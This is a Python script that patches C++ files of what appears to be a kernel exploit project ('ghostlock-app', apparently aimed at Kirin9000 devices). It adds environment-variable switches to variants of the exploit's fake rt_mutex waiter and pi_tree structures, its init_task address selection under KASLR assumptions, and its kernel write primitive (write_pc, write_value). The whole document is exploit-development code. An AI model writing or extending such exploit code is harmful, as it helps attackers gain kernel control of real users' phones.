"""Add the three suspicion switches as env-gated variants."""
import re

# ---------- 1) + 3) util.cpp: top-waiter empty and init_task address choice ----
p = r'E:\Kirin9000-43499\ghostlock-app\src\core\support\util.cpp'
s = open(p, encoding='utf-8').read()

old_task = """        uint64_t waiter_task = session::g_exploit_session.addresses.data_alias(
                ghostlock::profile::init_task());"""
new_task = """        /* GLK_INIT_IMAGE switches between the direct-map alias (delta 0
         * assumption) and the plain image address (KASLR-off assumption). */
        uint64_t waiter_task = std::getenv("GLK_INIT_IMAGE") != nullptr
                                   ? static_cast<uint64_t>(ghostlock::profile::init_task())
                                   : static_cast<uint64_t>(session::g_exploit_session.addresses.
                                         data_alias(ghostlock::profile::init_task()));"""
assert old_task in s
s = s.replace(old_task, new_task, 1)

old_lock_root = """            put32(p, kernel::LOCK_OFF + 0x00, 0);
            put64(p, kernel::LOCK_OFF + 0x08, (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x10, (session::g_exploit_session.heap.current.fake_w0));"""
new_lock_root = """            put32(p, kernel::LOCK_OFF + 0x00, 0);
            /* GLK_TOPTASK_EMPTY leaves lock->waiters an empty cached root, so
             * rt_mutex_top_waiter() has nothing to dereference. */
            const bool top_empty = std::getenv("GLK_TOPTASK_EMPTY") != nullptr;
            put64(p, kernel::LOCK_OFF + 0x08,
                  top_empty ? 0ULL
                            : (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x10,
                  top_empty ? 0ULL
                            : (session::g_exploit_session.heap.current.fake_w0));"""
assert old_lock_root in s
s = s.replace(old_lock_root, new_lock_root, 1)
if '#include <cstdlib>' not in s:
    s = s.replace('#include "common.h"', '#include "common.h"\n#include <cstdlib>', 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)

# ---------- 2) select_stack_route.cpp: pi_tree parent NULL -------------------
p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\route\select_stack_route.cpp'
t = open(p2, encoding='utf-8').read()
old = """                {5, write_pc, "pi_pc"},
                {6, write_value, "pi_right"},
                {7, 0, "pi_left"},"""
new = """                /* GLK_PITREE_NULL zeroes the pi_tree node: rb_parent(NULL)
                 * makes __rb_change_child() store into
                 * init_task->pi_waiters.rb_node instead of our target, which
                 * keeps the write harmless and skips any rb_next() walk. */
                {5, std::getenv("GLK_PITREE_NULL") != nullptr ? 0ULL : write_pc, "pi_pc"},
                {6, std::getenv("GLK_PITREE_NULL") != nullptr ? 0ULL : write_value, "pi_right"},
                {7, 0, "pi_left"},"""
assert old in t
t = t.replace(old, new, 1)
open(p2, 'w', encoding='utf-8', newline='\n').write(t)
print('three suspicion switches added: GLK_TOPTASK_EMPTY / GLK_PITREE_NULL / GLK_INIT_IMAGE')
